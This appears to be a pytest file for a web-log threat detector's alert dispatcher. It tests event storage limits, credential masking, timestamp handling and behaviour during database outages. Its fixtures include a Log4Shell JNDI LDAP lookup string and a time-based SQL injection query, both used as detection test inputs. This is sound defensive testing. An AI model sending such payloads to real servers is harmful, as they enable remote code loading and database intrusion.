"""
©AngelaMos | 2026
test_dispatcher.py

Tests that a detected threat is stored and published whatever
the client puts in the request

nginx passes method names of any length to the upstream and a
response can exceed 2 GiB, so the values written to
threat_events have to fit its columns. SQLite does not enforce
column sizes, which is why the stored values are compared with
the limits declared on the table. The event has to show the
payload that raised the alert, also behind padding, and must
not show credentials. It keeps the time of the request, which
can be long ago when a log is replayed. Also checks that an
alert still goes out when the database refuses the event, and
that the failure is counted

No alert may wait for the database, whether that is slow or
away, and no event may get lost meanwhile. Storage is the test
database behind a server that can take its time, that can be
away, or that stores an event and loses the answer. The events
have to be there afterwards, in their order, each of them
once, and with the time at which they were detected. As many
as fit into the memory for them can wait. The next one waits
for a place if the database works, and is only counted for the
statistics if it is away

Connects to:
  core/alerts/dispatcher  - AlertDispatcher
  core/database           - the errors of an outage
  core/ingestion/pipeline - Pipeline
  core/redaction          - redact_query, redact_url
  models/threat_event     - ThreatEvent
  api/threats             - stored events
"""

import asyncio
import json
from collections.abc import AsyncIterator, Sequence
from contextlib import asynccontextmanager
from datetime import UTC, datetime

import fakeredis.aioredis
import pytest
from httpx import AsyncClient
from redis.asyncio.client import PubSub
from sqlalchemy import Integer, SmallInteger, select, text
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker
from sqlalchemy.inspection import inspect

from app.core.alerts import ALERTS_CHANNEL
from app.core.alerts import dispatcher as dispatcher_module
from app.core.alerts.dispatcher import AlertDispatcher
from app.core.database import DatabaseTooSlowError, DatabaseUnavailableError
from app.core.detection.rules import RuleEngine
from app.core.ingestion.pipeline import Pipeline, ScoredRequest
from app.models.threat_event import ThreatEvent


INTEGER_LIMITS = {SmallInteger: 2**15 - 1, Integer: 2**31 - 1}

PAYLOAD = "${jndi:ldap://198.51.100.66/a}"
ESCAPED_QUOTE = "\\x22"

MOMENT = "22/Dec/2026:23:11:32 +0000"
MOMENT_WITHOUT_UTC = "01/Jan/0001:00:00:00 +1400"

NOT_DURING_THIS_TEST = 3600
POLL_SECONDS = 0.01
TIMEOUT_SECONDS = 30


def _sqli_line(
    method: str = "GET",
    path: str = "/index.php",
    size: int = 20,
    ip: str = "203.0.113.7",
    moment: str = MOMENT,
) -> str:
    """
    Log line for an SQL injection sent with an unusual method or answer
    """
    return (
        f'{ip} - - [{moment}] "{method} {path}?id=1%27+AND+SLEEP(5)-- HTTP/1.1" '
        f'200 {size} "-" "curl/8.11.1"'
    )


@pytest.fixture
async def redis() -> AsyncIterator[fakeredis.aioredis.FakeRedis]:
    """
    In-memory Redis with pub/sub
    """
    client = fakeredis.aioredis.FakeRedis(decode_responses = True)
    yield client
    await client.aclose()


async def _stop(dispatcher: AlertDispatcher) -> None:
    """
    End the dispatcher like the backend does, which may not take for ever
    """
    async with asyncio.timeout(TIMEOUT_SECONDS):
        await dispatcher.stop()


async def _run(
    line: str,
    redis: fakeredis.aioredis.FakeRedis,
    sessions: async_sessionmaker[AsyncSession],
) -> tuple[dict[str,
                int],
           list[dict[str,
                     object]]]:
    """
    Push one line through the pipeline, returning its counters and the alerts
    """
    dispatcher = AlertDispatcher(redis, sessions)
    async with redis.pubsub() as channel:
        await channel.subscribe(ALERTS_CHANNEL)
        pipeline = Pipeline(redis, RuleEngine(), on_result = dispatcher.dispatch)
        await pipeline.start()
        await pipeline.raw_queue.put(line)
        await pipeline.stop()
        await _stop(dispatcher)

        alerts = []
        while (message := await channel.get_message(timeout = 0.01)) is not None:
            if message["type"] == "message":
                alerts.append(json.loads(message["data"]))
    return pipeline.stats, alerts


@pytest.mark.parametrize(
    "line",
    [
        _sqli_line(),
        _sqli_line(method = "AAAAAAAAAAA"),
        _sqli_line(method = "VERSION-CONTROL"),
        _sqli_line(size = 3_000_000_000),
        _sqli_line(ip = "2001:db8::" + "0" * 60),
    ],
)
async def test_stored_event_fits_its_columns(
    line: str,
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
) -> None:
    """
    No value taken from the request exceeds what its column can hold
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    stats, alerts = await _run(line, redis, sessions)

    assert stats["dispatch_errors"] == 0
    assert len(alerts) == 1

    async with sessions() as session:
        event = (await session.execute(select(ThreatEvent))).scalar_one()

    checked = []
    for column in inspect(ThreatEvent).columns:
        value = getattr(event, column.key)
        length = getattr(column.type, "length", None)
        if length is not None and value is not None:
            assert len(value) <= length, column.key
            checked.append(column.key)
        if type(column.type) in INTEGER_LIMITS:
            assert value <= INTEGER_LIMITS[type(column.type)], column.key
            checked.append(column.key)
    assert {"source_ip", "request_method", "response_size", "status_code"} <= {*checked}


@pytest.mark.parametrize(
    ("query",
     "referer",
     "user_agent"),
    [
        (f"q={PAYLOAD}",
         "-",
         "curl/8.11.1"),
        ("",
         PAYLOAD,
         "curl/8.11.1"),
        ("",
         f"https://example.com/?q={PAYLOAD}",
         "curl/8.11.1"),
        ("",
         "-",
         PAYLOAD),
        (f"pad={'a' * 8000}&q={PAYLOAD}",
         "-",
         "curl/8.11.1"),
        (f"pad={ESCAPED_QUOTE * 7000}&q={PAYLOAD}",
         "-",
         "curl/8.11.1"),
        ("",
         f"https://example.com/?pad={'a' * 7000}&q={PAYLOAD}",
         "curl/8.11.1"),
        (f"{'pw=&' * 8000}q={PAYLOAD}",
         "-",
         "curl/8.11.1"),
        ("",
         f"https://example.com/?{'pw=&' * 8000}q={PAYLOAD}",
         "curl/8.11.1"),
    ],
)
async def test_analyst_can_read_the_payload(
    query: str,
    referer: str,
    user_agent: str,
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
    db_client: AsyncClient,
) -> None:
    """
    The text that raised an alert is in the event, wherever the client put it
    """
    line = (
        '203.0.113.7 - - [22/Dec/2026:23:11:32 +0000] '
        f'"GET /search?{query} HTTP/1.1" 200 20 "{referer}" "{user_agent}"'
    )
    await _run(line, redis, async_sessionmaker(db_engine, class_ = AsyncSession))

    [listed] = (await db_client.get("/threats")).json()["items"]
    event = (await db_client.get(f"/threats/{listed['id']}")).json()
    assert event == listed
    assert event["matched_rules"] == ["LOG4SHELL"]
    assert event["request_path"] == "/search"
    assert PAYLOAD in (event["query_string"] + event["referer"] + event["user_agent"])


async def test_event_keeps_the_time_of_the_request(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
    db_client: AsyncClient,
) -> None:
    """
    A log that is read months later does not make its attacks look current,
    neither in the event and the alert nor in the statistics
    """
    line = _sqli_line(moment = "01/Mar/2026:04:05:06 +0000")
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    before = datetime.now(UTC).replace(microsecond = 0, tzinfo = None)
    _, [alert] = await _run(line, redis, sessions)

    [event] = (await db_client.get("/threats")).json()["items"]
    assert event["requested_at"] == "2026-03-01T04:05:06"
    assert datetime.fromisoformat(event["created_at"]) >= before
    assert alert["timestamp"] == "2026-03-01T04:05:06Z"

    stats = (await db_client.get("/stats", params = {"range": "24h"})).json()
    assert stats["threats_stored"] == 0


async def test_event_scored_by_the_rules_names_no_model(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
    db_client: AsyncClient,
) -> None:
    """
    Without models there is no version to name
    """
    await _run(
        _sqli_line(),
        redis,
        async_sessionmaker(db_engine,
                           class_ = AsyncSession)
    )

    [event] = (await db_client.get("/threats")).json()["items"]
    assert event["model_version"] is None


async def test_live_alert_shows_the_query(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
) -> None:
    """
    Two attacks on one path can be told apart in the feed
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    _, [alert] = await _run(_sqli_line(), redis, sessions)

    assert alert["request_path"] == "/index.php"
    assert alert["query_string"] == "id=1%27+AND+SLEEP(5)--"


async def test_credentials_are_neither_stored_nor_published(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
) -> None:
    """
    Tokens in the attacked URL or in the page before it are masked
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    line = (
        '203.0.113.7 - - [22/Dec/2026:23:11:32 +0000] '
        f'"GET /search?token=s3cret&q={PAYLOAD} HTTP/1.1" 200 20 '
        '"https://example.com/reset?code=s3cret&step=2" "curl/8.11.1"'
    )
    _, alerts = await _run(line, redis, sessions)

    async with sessions() as session:
        event = (await session.execute(select(ThreatEvent))).scalar_one()
    assert event.query_string == f"token=***&q={PAYLOAD}"
    assert event.referer == "https://example.com/reset?code=***&step=2"
    assert alerts[0]["query_string"] == event.query_string
    assert "s3cret" not in event.model_dump_json() + json.dumps(alerts)


async def test_alert_is_published_when_the_event_cannot_be_stored(
    redis: fakeredis.aioredis.FakeRedis,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """
    A refused insert costs the stored row, not the live alert
    """
    def refuse() -> AsyncSession:
        """
        Fail the way a database does that does not take this event
        """
        raise ValueError("invalid byte sequence")

    _, alerts = await _run(_sqli_line(), redis, refuse)

    assert [alert["severity"] for alert in alerts] == ["HIGH"]
    assert await _counted_as_unstored(redis) == 1
    assert "invalid byte sequence" in caplog.text


class Storage:
    """
    The test database, which can take its time, can be away, and can store an
    event and lose the answer
    """
    def __init__(self, engine: AsyncEngine) -> None:
        self._sessions = async_sessionmaker(engine, class_ = AsyncSession)
        self.may_answer = asyncio.Event()
        self.may_answer.set()
        self.is_away = False
        self.answers_to_lose = 0
        self.attempts = 0
        self.stored = asyncio.Semaphore(0)

    @asynccontextmanager
    async def session(self) -> AsyncIterator[AsyncSession]:
        """
        A session as the dispatcher gets it
        """
        self.attempts += 1
        await self.may_answer.wait()
        if self.is_away:
            raise DatabaseUnavailableError
        async with self._sessions() as session:
            yield session
        self.stored.release()
        if self.answers_to_lose:
            self.answers_to_lose -= 1
            raise DatabaseTooSlowError

    async def paths(self) -> list[str]:
        """
        Attacked paths, in the order in which the events were stored
        """
        async with self._sessions() as session:
            rows = await session.execute(
                text("SELECT request_path FROM threat_events ORDER BY rowid")
            )
            return [*rows.scalars()]


@pytest.fixture
def storage(db_engine: AsyncEngine) -> Storage:
    """
    A database that works until a test says otherwise
    """
    return Storage(db_engine)


@pytest.fixture
async def dispatcher(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    monkeypatch: pytest.MonkeyPatch,
) -> AsyncIterator[AlertDispatcher]:
    """
    A dispatcher that tries again when the test stops it, and not before
    """
    monkeypatch.setattr(
        dispatcher_module,
        "DATABASE_RETRY_SECONDS",
        NOT_DURING_THIS_TEST
    )
    dispatcher = AlertDispatcher(redis, storage.session)
    yield dispatcher
    storage.may_answer.set()
    await _stop(dispatcher)


async def _detect(
    paths: Sequence[str],
    dispatcher: AlertDispatcher,
    redis: fakeredis.aioredis.FakeRedis,
    moment: str = MOMENT,
) -> dict[str,
          int]:
    """
    Send an attack on each path through the pipeline, and return its counters
    """
    pipeline = Pipeline(redis, RuleEngine(), on_result = dispatcher.dispatch)
    await pipeline.start()
    for path in paths:
        await pipeline.raw_queue.put(_sqli_line(path = path, moment = moment))
    await pipeline.stop()
    return pipeline.stats


async def _counted_as_unstored(redis: fakeredis.aioredis.FakeRedis) -> int:
    """
    How many threats the statistics add to the stored ones
    """
    keys = await redis.keys("threats:unstored:*")
    return sum([int(count) for key in keys for count in await redis.hvals(key)])


async def _heard(channel: PubSub, count: int) -> list[str]:
    """
    Attacked paths of the next live alerts
    """
    paths: list[str] = []
    while len(paths) < count:
        alert = await channel.get_message(
            ignore_subscribe_messages = True,
            timeout = POLL_SECONDS,
        )
        if alert is not None:
            paths.append(json.loads(alert["data"])["request_path"])
    return paths


async def test_alerts_do_not_wait_for_the_database(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
) -> None:
    """
    Somebody can react to every attack while the first event is on its way
    """
    paths = ["/first", "/second", "/third"]
    storage.may_answer.clear()
    async with redis.pubsub() as channel, asyncio.timeout(TIMEOUT_SECONDS):
        await channel.subscribe(ALERTS_CHANNEL)
        await _detect(paths, dispatcher, redis)
        assert await _heard(channel, len(paths)) == paths

    storage.may_answer.set()
    await _stop(dispatcher)
    assert await storage.paths() == paths


@pytest.mark.parametrize("had_an_outage", [False, True])
async def test_burst_waits_for_places_while_the_database_works(
    had_an_outage: bool,
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    A database that is slower than the attacks costs time, and no event
    """
    monkeypatch.setattr(dispatcher_module, "MAX_WAITING_EVENTS", 2)
    monkeypatch.setattr(dispatcher_module, "DATABASE_RETRY_SECONDS", POLL_SECONDS)
    paths = [f"/{i}" for i in range(6)]

    async with redis.pubsub() as channel, asyncio.timeout(TIMEOUT_SECONDS):
        if had_an_outage:
            storage.is_away = True
            await _detect(["/earlier"], dispatcher, redis)
            storage.is_away = False
            await storage.stored.acquire()

        await channel.subscribe(ALERTS_CHANNEL)
        storage.may_answer.clear()
        detection = asyncio.create_task(_detect(paths, dispatcher, redis))
        assert await _heard(channel, 3) == paths[: 3]
        storage.may_answer.set()
        stats = await detection
        await _stop(dispatcher)

    assert (await storage.paths())[-6 :] == paths
    assert stats["dispatch_errors"] == 0
    assert await _counted_as_unstored(redis) == 0


async def test_nobody_waits_for_a_place_during_an_outage(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    An outage that looks like a slow database at first ends the wait too
    """
    monkeypatch.setattr(dispatcher_module, "MAX_WAITING_EVENTS", 1)
    storage.is_away = True
    storage.may_answer.clear()

    async with redis.pubsub() as channel, asyncio.timeout(TIMEOUT_SECONDS):
        await channel.subscribe(ALERTS_CHANNEL)
        detection = asyncio.create_task(
            _detect(["/first",
                     "/second",
                     "/third"],
                    dispatcher,
                    redis)
        )
        assert await _heard(channel, 2) == ["/first", "/second"]
        storage.may_answer.set()
        assert await _heard(channel, 1) == ["/third"]
        stats = await detection

    assert stats["dispatch_errors"] == 2
    assert await _counted_as_unstored(redis) == 2


async def test_event_of_an_outage_keeps_the_time_of_its_detection(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
    db_client: AsyncClient,
) -> None:
    """
    Its details say when the attack was noticed, however late it is stored
    """
    storage.is_away = True
    began = datetime.now(UTC)
    await _detect(["/attacked"], dispatcher, redis)
    ended = datetime.now(UTC)

    storage.is_away = False
    await _stop(dispatcher)

    [event] = (await db_client.get("/threats")).json()["items"]
    detected = datetime.fromisoformat(event["created_at"]).replace(tzinfo = UTC)
    assert began <= detected <= ended


async def test_events_of_an_outage_are_stored_in_their_order(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
) -> None:
    """
    An attack that comes when the database is back goes behind the ones that
    still wait. None of them is a failure
    """
    storage.is_away = True
    during = await _detect(["/first", "/second"], dispatcher, redis)
    assert await storage.paths() == []

    storage.is_away = False
    after = await _detect(["/third"], dispatcher, redis)
    await _stop(dispatcher)

    assert await storage.paths() == ["/first", "/second", "/third"]
    assert during["dispatch_errors"] + after["dispatch_errors"] == 0
    assert await _counted_as_unstored(redis) == 0


async def test_database_that_is_away_is_left_alone_for_a_while(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
) -> None:
    """
    A task that tried again at once would keep a processor busy
    """
    storage.is_away = True
    await _detect(["/first", "/second", "/third"], dispatcher, redis)

    assert storage.attempts == 1


async def test_waiting_events_need_no_new_attack_to_be_stored(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    It can stay quiet for a long time after an attack
    """
    monkeypatch.setattr(dispatcher_module, "DATABASE_RETRY_SECONDS", POLL_SECONDS)
    for path in ("/first", "/second"):
        storage.is_away = True
        await _detect([path], dispatcher, redis)
        storage.is_away = False
        async with asyncio.timeout(TIMEOUT_SECONDS):
            await storage.stored.acquire()

    assert await storage.paths() == ["/first", "/second"]


async def test_event_whose_answer_was_lost_is_stored_once(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
) -> None:
    """
    The dispatcher cannot know that the first attempt has worked, and tries
    again
    """
    storage.answers_to_lose = 1
    await _detect(["/first", "/second"], dispatcher, redis)
    async with asyncio.timeout(TIMEOUT_SECONDS):
        await storage.stored.acquire()
    assert await storage.paths() == ["/first"]

    await _stop(dispatcher)

    assert await storage.paths() == ["/first", "/second"]
    assert await _counted_as_unstored(redis) == 0


async def test_memory_for_waiting_events_is_limited(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    An attacker must not be able to use up the memory during an outage. What
    finds no place is a failure, and is counted
    """
    monkeypatch.setattr(dispatcher_module, "MAX_WAITING_EVENTS", 3)
    storage.is_away = True
    stats = await _detect([f"/{i}" for i in range(5)], dispatcher, redis)
    assert stats["dispatch_errors"] == 2
    assert await _counted_as_unstored(redis) == 2

    storage.is_away = False
    await _stop(dispatcher)

    assert await storage.paths() == ["/0", "/1", "/2"]


async def test_shutdown_during_an_outage_counts_what_is_lost(
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """
    Memory ends with the process. The statistics and the log still know of
    the threats
    """
    storage.is_away = True
    await _detect(["/first", "/second"], dispatcher, redis)

    await _stop(dispatcher)

    assert await _counted_as_unstored(redis) == 2
    assert "2 threats are counted, but not stored" in caplog.text


@pytest.mark.parametrize(
    ("moment",
     "counted"),
    [(MOMENT,
      1),
     (MOMENT_WITHOUT_UTC,
      0)],
)
async def test_refused_event_does_not_hold_up_the_ones_behind_it(
    moment: str,
    counted: int,
    redis: fakeredis.aioredis.FakeRedis,
    storage: Storage,
    dispatcher: AlertDispatcher,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    What the database does not take now, it will not take later either
    """
    create = dispatcher_module.create_threat_event

    async def refuse_one(session: AsyncSession, scored: ScoredRequest) -> None:
        """
        Store every event but the one in the middle
        """
        if scored.entry.path == "/refused":
            raise ValueError("invalid byte sequence")
        await create(session, scored)

    monkeypatch.setattr(dispatcher_module, "create_threat_event", refuse_one)
    storage.is_away = True
    await _detect(["/first", "/refused", "/last"], dispatcher, redis, moment)

    storage.is_away = False
    await _stop(dispatcher)

    assert await storage.paths() == ["/first", "/last"]
    assert await _counted_as_unstored(redis) == counted
    assert dispatcher.store_errors == 1
